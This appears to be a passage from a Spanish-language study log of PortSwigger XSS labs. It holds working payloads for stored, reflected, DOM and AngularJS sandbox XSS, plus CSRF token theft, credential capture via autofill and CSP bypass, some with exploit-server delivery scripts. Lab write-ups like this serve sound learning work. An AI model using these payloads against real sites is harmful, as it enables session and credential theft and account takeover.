  data.append('website', 'http://www.zenshell.ninja');
  fetch('/post/comment', { method: 'POST', mode: 'no-cors', body: data });
}
</script>
~~~

**Resultado:** `administrator : <redactado>` → credenciales del admin capturadas, lab resuelto.

**Errores por el camino (lecciones):**
1. **No separar responsabilidades.** Mezclaba mentalmente el formulario y la captura
   en una sola pieza. Clic: son dos piezas — los campos disparan el autofill, el
   script lo recoge; el `onchange` es el puente que las une.
2. **Reutilizar código sin adaptarlo.** Copié el payload del lab de cookies y olvidé
   cambiar el `append('comment', …)`: seguía mandando `document.cookie` en vez de
   `usuario:password`. Revisa campo por campo qué envías al reaprovechar un exploit.
3. **Sintaxis.** Las comillas del template literal `${username} : ${password}`.

**Patrón madre:** un ataque = canal de captura + canal de salida. Tenía la salida
(self-POST, ya dominada) y me faltaba la captura; el fallo estaba en no distinguir
las dos mitades.

###  2026-12-03 — Lab: Exploiting XSS to bypass CSRF defenses
**Módulo:** XSS · **Tipo:** Stored · **Contexto:** HTML body · **Defensa:** token CSRF (bypaseada vía XSS)

**Objetivo:** cambiar el email de la víctima, formulario protegido por token CSRF.

**Idea clave:** el script corre en la sesión de la víctima, así que puede leer el token
legítimo y usarlo. El token del formulario de cambio de email no está en la página del
comentario (donde cae el XSS), sino en /my-account. El script tiene que:
  1. traerse /my-account con fetch y leer su HTML (response.text())
  2. parsear ese HTML y extraer el campo csrf (DOMParser → getElementsByName)
  3. POST a /my-account/change-email con ese token

**Payload:**
~~~html
<script>
fetch('/my-account')
  .then(respuesta => respuesta.text())
  .then(html => {
    var doc   = new DOMParser().parseFromString(html, 'text/html');
    var token = doc.getElementsByName('csrf')[0].value;
    fetch('/my-account/change-email', {
      method: 'POST',
      body: 'email=carlos@gmail.com&csrf=' + token
    });
  });
</script>
~~~

**Errores / aprendizajes:**
1. Primer intento: ignoraba la respuesta del fetch y leía el token del DOM actual
   (document.getElementsByName) → ese es el token del comentario, no el de /my-account.
   El `document` global solo ve la página en curso.
2. Asincronía: el POST debe ir DENTRO del .then, cuando ya tengo HTML y token; si no,
   se lanza antes de que llegue nada.
3. Para leer con getElements desde otra página hay que construir un documento nuevo a
   partir del HTML traído (new DOMParser().parseFromString), no usar el document global.

**Nota:** resolvió SIN Content-Type explícito; el endpoint lo aceptó. En otros contextos
haría falta application/x-www-form-urlencoded.

**Patrón madre:** un token CSRF solo protege si el atacante no puede leerlo. Con un XSS en
la sesión de la víctima, cualquier token de cliente es legible → la protección CSRF por
token no resiste a un XSS. XSS = game over.

### 2026-12-05 — XSS: bloque de filtros

### Lab: Reflected XSS into HTML context with most tags and attributes blocked
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** HTML body · **Defensa:** filtro de tags/atributos (allowlist)

**Objetivo:** ejecutar print() con casi todas las etiquetas y atributos bloqueados.

**Método de la familia "filtros" (vale para los ~13 labs del bloque):** no inventar payloads,
ENUMERAR qué deja pasar el filtro con Burp Intruder:
  1. Pasada 1 — tags: §marcador§ en el nombre de etiqueta, lista de tags del cheat sheet de
     PortSwigger como payloads. → etiqueta permitida: body.
  2. Pasada 2 — eventos: fijar <body §x§=1>, lista de events. → evento útil: onresize.

**Trampa 1 — el status no es la señal.** Todas las respuestas daban 200 (permitidas y
bloqueadas). La diferencia estaba en la LONGITUD: las bloqueadas traen "not allowed" y miden
distinto. Ordenar por Response length y confirmar leyendo la respuesta. (Patrón: verde ≠ limpio.)

**Trampa 2 — pasar el filtro ≠ dispararse.** onbeforeinput pasaba el filtro pero exige que el
usuario teclee en un editable → no disparable en el bot. onresize sí se puede forzar desde fuera.

**Entrega (exploit server):** un iframe que apunta al lab con el payload y cambia su propio
tamaño al cargar → fuerza el resize → dispara onresize en la víctima.
~~~html
<body onresize="print()">   <!-- payload reflejado -->

<iframe src="https://LAB-ID.web-security-academy.net/?search=%3Cbody%20onresize%3Dprint()%3E"
        onload="this.style.width='100px'"></iframe>
~~~

**Confirmación:** en el access log, el GET a /exploit/ vino de 10.0.3.83 con user-agent
"(Victim)" — el bot real, no mi IP. Disparó en la víctima.

**Patrón madre:** contra un allowlist, deja de adivinar y enumera. Dos preguntas en cadena:
qué etiqueta pasa, y qué evento de esa etiqueta puedo DISPARAR (no solo colar). La herramienta
(Intruder + cheat sheet) hace el trabajo pesado.

---

### Lab: Reflected XSS into HTML context with all tags blocked except custom ones
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** HTML body · **Defensa:** filtro de tags (solo custom pasan)

**Objetivo:** inyectar un custom tag que haga alert(document.cookie) automáticamente.

**Idea clave:** el filtro bloquea todas las etiquetas HTML conocidas, pero no las custom
(inventadas, tipo <xss>), porque no están en su lista. Un custom tag no hace nada solo, así
que el reto es colgarle un evento y conseguir que se dispare sin interacción.

**Las piezas:**
  - <xss>                          → custom tag, pasa el filtro.
  - onfocus=alert(document.cookie) → evento que salta al recibir foco.
  - tabindex=1                     → hace el elemento enfocable (los custom no lo son por defecto).
  - id=X + fragmento #X en la URL  → el navegador salta al elemento con ese id y lo enfoca al
                                     cargar → dispara onfocus. (El id es sensible a mayúsculas: #X ≠ #x.)

**Entrega (exploit server):** un <script> que redirige al bot a la URL del lab con el payload
en el search y terminando en #X:
~~~html
<script>
location = "https://LAB-ID.web-security-academy.net/?search=%3Cxss+id%3DX+onfocus%3Dalert%28document.cookie%29%20tabindex%3D1%3E#X";
</script>
~~~

**Errores por el camino:**
1. Primer payload con un document.cookie suelto como atributo (no hacía nada); el handler va
   completo: onfocus=alert(document.cookie).
2. Faltaba tabindex → sin él, el #X no enfoca nada.
3. location sin comillas (es un string) y URL sin ?search ni #X.
4. Espacio de más antes del #X y un + sobrante: limpieza de encoding.
5. (El importante) Releer el enunciado: pedía alert(document.cookie), no print(). Corregido
   antes de entregar.

**Patrón madre:** cuando bloquean lo conocido, usa lo que no está en la lista (custom tags).
Y colar el evento no basta: hay que poder DISPARARLO — aquí, foco forzado con tabindex +
fragmento #id en la URL.

### Lab: Reflected XSS with event handlers and href attributes blocked (Expert)
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** HTML body · **Defensa:** event handlers Y href bloqueados

**Objetivo:** inyectar un vector que, al hacer clic, ejecute alert() — sin event handlers ni href a mano.

**Por qué rompe el método anterior:** enumerar eventos con Intruder no sirve: están TODOS
bloqueados por diseño (conjunto vacío). Hay que cambiar de clase de técnica: ejecutar SIN
evento y SIN href literal.

**Idea clave (SVG animation):** un <svg><a> donde un <animate attributeName=href ...> ASIGNA
el href al enlace de forma indirecta. Como el href= no está escrito a mano (es el valor de
attributeName), el filtro no lo ve. El disparador no es un evento, es un CLIC en el enlace.

**Payload:**
~~~html
<svg width="200" height="50"><a><animate attributeName="href" values="javascript:alert(document.cookie)"/><text x="10" y="30" font-size="20" fill="blue">Click Me</text></a></svg>
~~~

**Sin exploit server:** este lab NO tiene exploit server. El SVG es markup inline inyectado
por ?search= (no es un archivo que se sube); el "Click Me" se renderiza en la propia página y
el clic lo doy yo → alert salta en mi navegador → Solved.

**Errores por el camino:**
1. Seguía intentando colgar un evento (onend) — pero todos los eventos están bloqueados.
2. Pensé que había que SUBIR un .svg y busqué botón de subida; no: es markup inline por search.
3. El "Click Me" no se renderizaba → faltaba tamaño en el <svg> (width/height) y en el texto
   (font-size, coordenadas dentro del lienzo).
4. Sin comillas en values/attributeName el parser cortaba el valor al reflejarse; con comillas
   (y animate dentro del <a>) armó el href y funcionó.

**Verificación:** en el inspector, confirmar que el <a> gana href="javascript:..." tras cargar
= vector armado.

**Patrón madre:** cuando cierran una categoría entera (todos los eventos, href literal), deja
de enumerar dentro de ella y busca un MECANISMO distinto. Aquí: asignar el atributo de forma
indirecta (SVG animate) en vez de escribirlo. Y el disparador puede ser interacción (clic),
no solo un evento automático.

**Nota:** el lab solo exige llamar a alert(); alert(1) o alert(document.cookie) resuelven igual.

### 2026-12-07 — XSS: bloque de filtros (cont.)

### Lab: Reflected XSS with some SVG markup allowed
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** HTML body · **Defensa:** filtro; solo algo de markup SVG permitido

**Objetivo:** ejecutar alert() usando solo el markup SVG que el filtro deja pasar.

**Método (el de siempre en filtros):** partiendo del tag permitido (svg), enumerar eventos con
Burp Intruder y quedarse con el que pasa. → único evento que devolvía 200: onbegin.

**Payload:**
~~~html
<svg><animatetransform onbegin=alert(1) attributeName=transform>
~~~

**Idea clave:** onbegin es un evento de animación SVG: salta cuando la animación COMIENZA, y las
animaciones arrancan solas al cargar. Por eso este lab es más simple que el de href blocked —
aquí NO hace falta clic ni interacción, el evento se dispara automáticamente. El
attributeName=transform hace válido el <animatetransform> para que la animación exista y arranque.

**Patrón madre:** mismo método de enumeración, pero ampliando el repertorio a los eventos
específicos de SVG (onbegin, onend, onrepeat...) que las listas de eventos HTML clásicos suelen
olvidar. Y distinguir: evento auto-disparado (onbegin, onload) vs evento que requiere clic.

### Lab: Reflected XSS into attribute with angle brackets HTML-encoded
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** atributo HTML (value de un input) · **Defensa:** <> encodeados, " NO

**Objetivo:** ejecutar alert() cuando el input se refleja dentro del value de un atributo y los <> están HTML-encoded.

**Idea clave:** el input cae dentro de value="..." de la <input> del buscador. Como los <>
vuelven como &lt;/&gt;, NO puedo abrir etiqueta nueva. Pero la " NO está encodeada → cierro el
value con una " y, al estar ya dentro de la <input>, añado un atributo nuevo (un evento) a esa
misma etiqueta. No necesito tag nuevo: aprovecho el que ya hay.

**Payload (en el search):** cell"autofocus onfocus="alert(1)"
  → resultado: <input ... value="cell"autofocus onfocus="alert(1)"">
  El autofocus fuerza el foco al cargar y dispara onfocus sin interacción.

**Lección de método — el inspector engaña:** muestra el DOM ya DECODIFICADO, así que no se ve
el encoding real. Para saber qué sobrevive hay que mirar la RESPONSE cruda (Burp / Ctrl+U), no el DOM.

**Cómo "ver" el contexto:** buscar un marcador único y localizarlo en la respuesta cruda →
aparece dentro de value="MARCADOR". Luego probar " y ver si vuelve literal (rompe) o &quot;.

**Patrón madre (atributo):** la pregunta es "¿puedo salir del atributo?". Si la " sobrevive,
cierro el atributo y cuelgo un evento en la MISMA etiqueta. Cerrar la comilla "libera" el resto
del tag para inyectar.

### Lab: Stored XSS into anchor href attribute with double quotes HTML-encoded
**Módulo:** XSS · **Tipo:** Stored · **Contexto:** atributo href de un <a> · **Defensa:** comillas dobles HTML-encoded

**Objetivo:** ejecutar alert() a través del href del enlace que la web genera con el campo website del comentario.

**Idea clave:** al rellenar el campo WEBSITE de un comentario, la web envuelve tu nombre en
<a href="TU_WEBSITE">NOMBRE</a>. Ya controlas un href existente — no hace falta inyectar ninguna
etiqueta. Las comillas dobles están encodeadas, así que NO puedes salir del href con "; pero no
necesitas salir: si tú eres el valor del href, basta con que sea una URL javascript:.

**Payload (campo website):** javascript:alert(1)
  → la web genera: <a href="javascript:alert(1)">NOMBRE</a> → al pulsar el nombre, salta el alert.

**Errores por el camino:**
1. Lo intentaba por el campo NAME inyectando un <a> entero → todo se encodeaba (&lt;, &quot;),
   callejón sin salida. El sitio correcto es WEBSITE (el único que acaba en un href).
2. Puse el valor con comillas: "javascript:alert(1)" → href="&quot;...&quot;", URL inválida, no
   dispara. Sin comillas → href válido.

**Patrón madre:** cuando el lab dice "into X attribute", busca dónde la aplicación TE deja
controlar ese atributo directamente, en vez de inyectar la etiqueta entera. Si ya controlas el
valor, no rompes comillas: necesitas un valor que ejecute (javascript:).

### Lab: Reflected XSS in canonical link tag
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** href del <link rel=canonical> (en el <head>) · **Defensa:** elemento no interactivo, sin eventos directos

**Objetivo:** ejecutar alert() inyectando en el canonical link tag, disparado por atajo de teclado.

**Idea clave:** el query string se refleja dentro del href del <link rel="canonical" href='...'>.
No se inyecta etiqueta nueva: se rompe el href (comilla simple ') y se cuelgan atributos en el
PROPIO <link>: accesskey + onclick. El <link> no es clicable, pero accesskey lo hace activable
por teclado, y al activarlo salta onclick.

**Payload (en la URL):** ?'accesskey='X'onclick='alert(1)
  → <link rel="canonical" href='...?' accesskey='X' onclick='alert(1)'>
  → disparo en Mac: Ctrl+Alt(Option)+X.

**Errores por el camino:**
1. Intenté inyectar un <input accesskey onclick> nuevo → no era eso; hay que añadir atributos al
   <link> que ya existe.
2. No cerraba el href → accesskey quedaba DENTRO del href, no como atributo real (la tecla no hacía
   nada). Fix: empezar el payload con ' para cerrar el href.
3. Una comilla simple de más al final del alert rompía el parseo.
4. (El que lo resolvió) Un ESPACIO (%20) entre accesskey='X' y onclick rompía el vector; pegándolos
   sin espacio funcionó.

**Verificación:** en view-source, confirmar que accesskey y onclick cuelgan del <link> (fuera del href).

**Patrón madre:** "in X tag" → añade atributos a la etiqueta existente rompiendo su atributo, no
inyectes una nueva. Para elementos no interactivos: accesskey + onclick = disparo por teclado.

### Lab: Reflected XSS into a JavaScript string with single quote and backslash escaped
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** dentro de un string de JavaScript · **Defensa:** ' y \ escapados

**Objetivo:** ejecutar alert() cuando el input cae en un string JS con ' y \ escapados.

**Contexto real (view-source):**
  var searchTerms = 'TU_INPUT';
  document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');

**Idea clave:** no se puede romper el string (la ' vuelve como \' y la \ como \\). En vez de
pelear con el string, se sale del BLOQUE <script> entero con </script>: el parser HTML cierra el
script en cuanto ve </script>, aunque esté dentro de un string de JS. Ya en contexto HTML, se
inyecta un tag nuevo.

**Payload (search):** </script><img src=1 onerror=alert(document.domain)>
  → cierra el <script>, y el <img> con src inválido dispara onerror → alert.

**Patrón madre:** si no puedes romper el contexto por dentro (string escapado), rompe el
contenedor. </script> te saca de cualquier string JS porque el parser HTML prevalece.

### 2026-12-08 — XSS into JavaScript

### Lab: Reflected XSS into a JavaScript string with angle brackets HTML encoded
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** dentro de un string de JavaScript · **Defensa:** <> HTML-encoded (pero ' NO escapada)

**Objetivo:** ejecutar alert() cuando el input cae en un string JS y los <> están HTML-encoded.

**Contexto (view-source):**
  var searchTerms = 'TU_INPUT';

**Idea clave:** a diferencia del lab anterior (donde ' y \ estaban escapados y había que salir con
</script>), aquí SOLO están encodeados los <>. La ' NO está escapada → se rompe el string de JS
directamente con una '. No hace falta ninguna etiqueta, así que el encoding de <> es irrelevante.
Pista del enunciado: menciona "angle brackets" pero NO la comilla.

**Payload (search):** '-alert(1)-'
  → var searchTerms = ''-alert(1)-'';
  Queda como expresión JS válida: '' - alert(1) - '' (la comilla final del servidor empareja con la
  mía). alert() se ejecuta.

**Error por el camino:** al principio no neutralizaba la comilla de cierre que el servidor pega al
final → JS inválido → no saltaba. Dos arreglos: comentar la cola con //, o integrar el alert en una
expresión ('-alert(1)-').

**Patrón madre (romper un string JS):** la línea ENTERA tiene que quedar como JS sintácticamente
válido, incluido lo que el servidor añade detrás. O comentas la cola (//) o la integras en una
expresión (-...-).

**Nota URL-encode vs HTML-encode:** el URL-encode es transporte (el server lo decodifica); el
HTML-encode (<> → &lt;) es la defensa. Aquí la defensa son los <>, que no necesito.

### Lab: Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** string de JavaScript · **Defensa:** <> y " HTML-encoded; ' escapada con \ (pero el \ NO se escapa a sí mismo)

**Objetivo:** ejecutar alert() cuando la comilla simple está escapada.

**Idea clave:** no puedo meter una ' directa porque el servidor la escapa (' → \'). PERO el
backslash no se escapa a sí mismo. Si meto \', el servidor escapa mi ' con otro \, y queda \\':
  - \\ = backslash literal (el escape queda neutralizado)
  - ' = comilla SIN escapar → cierra el string
Así cierro el string pese a la defensa. Se ataca el MECANISMO de escape, no la comilla directa.

**Payload (search):** \'-alert(1)//
  → var searchTerms = '\\'-alert(1)//';
  → '\\' (string con un backslash) - alert(1) // ';
  El - une el string cerrado con alert(1) en una expresión válida; alert() se ejecuta; // comenta la cola.

**Sobre el "-":** es un operador que une string + alert(1) en UNA expresión. Sin operador,
'texto' alert(1) es error de sintaxis. Con 'texto' - alert(1), JS evalúa la expresión (aritmética,
el resultado da igual) pero LLAMA a alert() al hacerlo. Vale +, -, * ...

**Patrón madre:** cuando escapan la ', ataca el escape: si el \ no se escapa a sí mismo, un \ tuyo
neutraliza el del servidor. Y tras romper el string, une tu código con un operador o comenta la cola.

### Lab: Reflected XSS in a JavaScript URL with some characters blocked (Expert)
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** URL javascript: (fetch del enlace "Back to Blog") · **Defensa:** postId validado + () y otros bloqueados

**Objetivo:** llamar a alert() dentro de un javascript: URL con paréntesis bloqueados.

**Técnicas (basado en el research de PortSwigger "XSS without parentheses and semi-colons"):**
- Bypass de validación del postId con &: postId=3 (válido) + payload tras el &, que igual se refleja.
- El navegador url-decodifica el javascript: URL al hacer clic → la ' viaja como %27 y rompe el string al activarse.
- Se añaden argumentos al fetch(...) en vez de cerrar su ( (bloqueado): ' cierra el body, } cierra el objeto.
- Llamar a función SIN paréntesis: onerror=alert + throw → el navegador llama a alert(mensaje) por ti.
- Ejecutar un throw (sentencia) donde solo caben expresiones: se aloja en el cuerpo {} de una arrow function,
  se asigna a toString, y window+'' fuerza la coerción → ejecuta la flecha → throw → onerror → alert.
- /**/ como espacio.

**Payload (postId):** 3&'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'

**Resultado:** alert muestra "Uncaught 1337" (onerror recibe el mensaje del error lanzado).

**Patrón madre:** cuando bloquean () y ;, no se renuncia a ejecutar — se cambia de mecanismo:
el motor del navegador llama funciones por ti (onerror, toString, coerciones). Conocer que la
técnica EXISTE es el 90%; por eso leer la research es parte del trabajo.

### 2026-12-09 — XSS into JavaScript

### Lab: Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped
**Módulo:** XSS · **Tipo:** Stored · **Contexto:** atributo de evento onclick · **Defensa:** <> y " HTML-encoded; ' y \ escapados (a nivel JS)

**Objetivo:** ejecutar alert(document.domain) desde el campo website, reflejado en un onclick.

**Idea clave:** el website cae dentro de un onclick="...'WEBSITE'...". Las defensas escapan ' y \ A
NIVEL JS, pero el valor de un atributo HTML se DECODIFICA primero por el parser. Si meto la entidad
HTML &apos; (= '), el parser la convierte en ' ANTES de que el motor JS vea la línea → rompo el
string burlando el escape. No mando una ' (que escaparían), mando &apos;.

**Payload (campo website):** http://&apos;-alert(document.domain)-&apos;
  - http:// → pasa el pattern del campo (exige http:/https:)
  - &apos; → el parser lo decodifica a ' → cierra el string del onclick
  - -alert(document.domain)- → alert integrado en expresión con operadores (como en labs previos)
  - &apos; final → deja el onclick sintácticamente válido

**Patrón madre:** en atributos de evento, el valor se HTML-decodifica antes de ejecutarse como JS.
Un escape a nivel JS (de ' y \) NO protege contra entidades HTML: &apos; / &#39; se convierten en '
DESPUÉS del escape. Orden de capas: HTML-decode primero, JS después.

### Lab: Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped
**Módulo:** XSS · **Tipo:** Reflected · **Contexto:** template literal (backticks) · **Defensa:** <>, ', ", \, ` todos Unicode-escaped

**Objetivo:** ejecutar alert(document.domain) con el input dentro de un template literal.

**Contexto:** var message = `Welcome, SEARCH_INPUT`;

**Idea clave:** no hace falta romper NADA. Todos los caracteres de ruptura (<>, comillas, \, backtick)
están Unicode-escapados → no puedes salir del template literal. PERO los template literals ejecutan
las expresiones dentro de ${...}. Inyectas una sustitución y el motor la evalúa como JS, sin escapar
ni cerrar nada.

**Payload (search):** ${alert(document.domain)}
  → `Welcome, ${alert(document.domain)}` → la sustitución ejecuta alert.

**Patrón madre:** reconoce el contenedor. En un template literal no peleas por salir: usas su propia
mecánica (${}) para ejecutar. A veces la "rotura" no es romper, es aprovechar una característica del contexto.

### 2026-12-12 — XSS: AngularJS sandbox (CSTI)

### Lab: Reflected XSS with AngularJS sandbox escape without strings (Expert)
**Módulo:** XSS · **Tipo:** Reflected (client-side template injection) · **Contexto:** expresión AngularJS evaluada por $parse · **Defensa:** sin $eval, sin strings, sandbox AngularJS 1.4.4

**Objetivo:** ejecutar alert() escapando el sandbox de AngularJS sin $eval ni strings.

**Mecanismo (la clave):** cada parámetro de la URL se mete en `var key = '<NOMBRE_DEL_PARAM>'` y luego
`$parse(key)($scope.query)` lo evalúa → el NOMBRE del parámetro se evalúa como expresión AngularJS.
Por eso el payload va en la URL como 2º parámetro (?search=1&PAYLOAD=1), no en el search box.

**Piezas del escape:**
- Sin strings → toString().constructor = String (sin comillas); fromCharCode(...) construye cadenas por códigos.
- Romper el sandbox → toString().constructor.prototype.charAt=[].join (sobrescribe charAt, que el sandbox usa).
- Sin $eval → el filtro orderBy evalúa su expresión-predicado (motor de ejecución alternativo).
- El %3d de la URL = el "=" de charAt=, encodeado para que no se lea como separador de parámetro.

**Payload usado:**
?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,49,125,32,125,32,125,59,97,108,101,114,116,40,49,41,47,47)=1
  fromCharCode(...) = "x=1} } };alert(1)//" → las } } } cierran el wrapper del sandbox, alert(1) ejecuta, // comenta.
  (Alternativa equivalente: fromCharCode de "x=alert(1)" → 120,61,97,108,101,114,116,40,49,41)

**Problema de entorno (patrón confirmado):** en el navegador normal AngularJS no cargaba (el {{value}}
salía literal = sin bootstrap; peticiones failed/canceled). Resuelto vía Burp Suite. "Sospecha del
entorno antes que del método".

**Patrón madre:** en CSTI, no rompes HTML — escapas el sandbox del framework con su propia maquinaria
(charAt, orderBy, toString, constructor, fromCharCode). Y si no ejecuta estando todo bien, sospecha de
que el framework haya cargado.

### Lab: Reflected XSS with AngularJS sandbox escape and CSP (Expert)
**Módulo:** XSS · **Tipo:** Reflected (CSTI) · **Contexto:** expresión AngularJS en el h1 (ng-app ng-csp) · **Defensa:** CSP + sandbox AngularJS 1.4.4

**Objetivo:** bypass de CSP + escape del sandbox + alert(document.cookie) de la víctima.

**Bypass de CSP (la clave):** la CSP bloquea <script> inline, pero una DIRECTIVA de AngularJS es un
atributo HTML, no un script inline → la CSP la deja pasar y Angular ejecuta su expresión. No se inyecta
un <script>, se inyecta un elemento con una directiva de evento (ng-focus).

**Piezas (reutilizando trucos previos):**
- Elemento con directiva: <input id=x ng-focus=...> (CSP lo permite).
- Auto-disparo: id=x + fragmento #x → fuerza el foco → salta ng-focus (truco del lab de custom tags).
- Escape del sandbox (modo ng-csp, strings SÍ permitidos → sin fromCharCode):
  $event.composedPath()|orderBy:'(z=alert)(document.cookie)'
  composedPath() da un array; orderBy evalúa su predicado string vía $parse; (z=alert) asigna alert a z
  y (document.cookie) lo llama → alert(document.cookie).

**Payload (search):** <input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x

**Entrega (exploit server, cookie de la víctima):**
~~~html
<script>
location = "https://LAB-ID.web-security-academy.net/?search=<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x";
</script>
~~~

**Error por el camino:** la cadena del location no estaba cerrada (faltaba la " final) → string sin
terminar → script no ejecutaba. Releído varias veces sin verlo. Lección: releer no es revisar; cuenta
comillas/paréntesis o usa ojos frescos.

**Patrón madre:** contra CSP, no pelees por inyectar scripts — busca lo que la política SÍ permite
(atributos, directivas de framework) y ejecútalo por ahí. La CSP controla scripts, no la lógica del framework.

### 2026-12-15 — XSS: DOM-based

### Lab: Reflected DOM XSS
**Módulo:** XSS · **Tipo:** DOM-based (híbrido: source reflejado por el servidor, sink en el cliente) · **Defensa:** el servidor escapa las comillas

**Objetivo:** ejecutar alert() aprovechando que el JS cliente evalúa la respuesta del servidor.

**Source → Sink:**
- Source: el searchTerm, reflejado por el servidor dentro de un JSON de respuesta.
- Sink: eval('var searchResultsObj = ' + this.responseText) → el JS cliente evalúa TODA la respuesta
  como código. Cualquier JS que cuele dentro del JSON se ejecuta.

**Idea clave:** como se evalúa el JSON entero, rompiendo el string del searchTerm e inyectando JS se
ejecuta. El servidor escapa la " pero no la \ → truco de la barra invertida (igual que el onclick): mi \
neutraliza el escape del servidor y libera la ".

**Payload (search):** \"-alert(1)}//
  - \"        → la barra libera la comilla y cierra el string del searchTerm
  - -alert(1) → integra el alert en una expresión válida (operador)
  - }         → cierra el objeto que eval espera
  - //        → comenta la cola del JSON que sobra

**Patrón madre:** en DOM XSS el sink está en el cliente. Si el sink es eval (o similar) sobre datos que
controlas, el juego es inyectar JS válido en ese flujo. Las técnicas de escape (barra, operador, //) se
reutilizan de los labs de contexto JavaScript.

---

### Lab: Stored DOM XSS
**Módulo:** XSS · **Tipo:** Stored DOM-based · **Contexto:** sink innerHTML · **Defensa:** escapeHTML() — pero MAL implementada

**Objetivo:** ejecutar alert() desde un comentario almacenado, insertado vía innerHTML.

**Source → Sink:**
- Source: el comentario almacenado (campo Name/author o body).
- Sink: firstPElement.innerHTML / commentBodyPElement.innerHTML = escapeHTML(...) → innerHTML parsea HTML.

**El bug (la clave):** la función de escape está rota:
  function escapeHTML(html){ return html.replace('<','&lt;').replace('>','&gt;'); }
  String.replace con un STRING (no regex global) reemplaza SOLO la primera ocurrencia → solo se escapa el
  primer < y el primer >; el resto pasa sin escapar a innerHTML.

**Truco:** anteponer un <> señuelo que gasta el único escape, y la etiqueta real sobrevive:
  Payload (campo comentario o Name): <><img src=1 onerror=alert(1)>
  → tras el escape: &lt;&gt;<img src=1 onerror=alert(1)> → el <img> queda vivo → onerror → alert.

**Por qué el website NO era el vector:** va por setAttribute("href", ...) → al re-serializar con innerHTML
las comillas del atributo se encodean → no se puede romper. (El javascript:/href era la técnica de otro lab.)

**Patrón madre:** que exista "un escapeHTML" no significa que proteja — hay que leer CÓMO está implementado.
Un .replace sin regex global (/g) o replaceAll solo escapa la primera ocurrencia: agujero.

**Lección de método:** leer TODO el JS del flujo, no solo la línea del sink. El bug estaba en una función
helper fuera de pantalla. Búsqueda global (Cmd+Shift+F en Sources) para encontrar las definiciones.

### 2026-12-16 — XSS: DOM-based (cont.)

### Lab: DOM XSS in document.write sink using source location.search
**Módulo:** XSS · **Tipo:** DOM-based · **Contexto:** document.write → atributo src de un <img> · **Defensa:** ninguna (document.write directo)

**Objetivo:** ejecutar alert() vía el sink document.write alimentado por location.search.

**Source → Sink:**
- Source: location.search → URLSearchParams.get('search') (el parámetro search de la URL).
- Sink: document.write('<img src="...searchTerms='+query+'">') → escribe HTML sin sanitizar.

**Idea clave:** query cae dentro del src de un <img>, entre comillas. Cierras el atributo y el tag y añades
un elemento nuevo que auto-dispara. document.write parsea el HTML que escribes.

**Payload (search):** "><svg onload=alert(1)>
  - "   → cierra el atributo src
  - >   → cierra la etiqueta <img
  - <svg onload=alert(1)> → elemento nuevo; onload salta solo al renderizar → alert

**Nota:** los () NO estaban bloqueados; solo se veían como %28/%29 URL-encodeados en la URL, pero
URLSearchParams.get() los decodifica a () antes del document.write, así que alert(1) corre bien. El SVG
onload es el vector correcto para el contexto document.write/img (auto-dispara sin interacción).

**Patrón madre:** DOM XSS con source location.search → sink document.write: identifica en qué contexto HTML
cae tu query (aquí, atributo de un img), rómpelo e inyecta un tag auto-disparado (svg onload / img onerror).

### 2026-12-17 — XSS: DOM-based

### Lab: DOM XSS in document.write sink using source location.search inside a select element
**Módulo:** XSS · **Tipo:** DOM-based · **Contexto:** document.write → dentro de un <select> (en un <option>) · **Defensa:** ninguna

**Objetivo:** ejecutar alert() vía document.write, con el input dentro de un <select>.

**Source → Sink:**
- Source: location.search → URLSearchParams.get('storeId').
- Sink: document.write('<option selected>'+store+'</option>') dentro de un <select>.

**El giro:** mismo source/sink (location.search → document.write), pero el input cae DENTRO de un <select>.
Un <select> solo procesa <option>s; un <img>/<svg> inyectado ahí dentro no se dispara. Hay que SALIR primero.

**Payload (parámetro storeId en la URL):** </select><svg onload=alert(1)>
  - </select> → cierra el select (y el <option> abierto de paso) → contexto HTML normal
  - <svg onload=alert(1)> → elemento auto-disparado, ya fuera del select → alert

**Patrón madre:** mismo source/sink, pero EL CONTEXTO MANDA. Antes de inyectar, sal del contenedor que
neutraliza tu tag (un <select> solo renderiza <option>s).

---

### Lab: DOM XSS in innerHTML sink using source location.search
**Módulo:** XSS · **Tipo:** DOM-based · **Contexto:** sink innerHTML (elemento de resultados) · **Defensa:** ninguna

**Objetivo:** ejecutar alert() vía innerHTML alimentado por location.search.

**Source → Sink:**
- Source: location.search → el parámetro search.
- Sink: element.innerHTML = searchTerm → parsea HTML.

**Payload (search):** <svg onload=alert(1)>
  innerHTML parsea el HTML; el <svg onload> auto-dispara. (Nota: innerHTML NO ejecuta un <script> inyectado,
  por eso se usa un tag con evento auto-disparado: svg onload / img onerror.)

**Patrón madre:** sink innerHTML en contexto HTML normal = inyección directa de tag auto-disparado. No hace
falta romper ni cerrar nada (no estás dentro de un atributo ni de un select): el tag entra tal cual.

### 2026-12-19 — XSS: DOM-based (cont.)

### Lab: DOM XSS in jQuery anchor href attribute sink using location.search source
**Módulo:** XSS · **Tipo:** DOM-based · **Contexto:** sink jQuery .attr("href", ...) en el enlace "Back" · **Defensa:** ninguna

**Objetivo:** ejecutar alert(document.cookie) a través del href del enlace Back.

**Source → Sink:**
- Source: location.search → parámetro returnPath.
- Sink: $('#backLink').attr("href", returnPath) → pone el valor como href del enlace.

**Idea clave:** si el href del enlace es un javascript: URL, al PULSAR el enlace se ejecuta. No es
auto-disparo: requiere clic.

**Payload (URL):** ?returnPath=javascript:alert(document.cookie)  → luego clic en "Back".

**Error por el camino:** usé returnUrl en vez de returnPath (el nombre real del parámetro en el código).
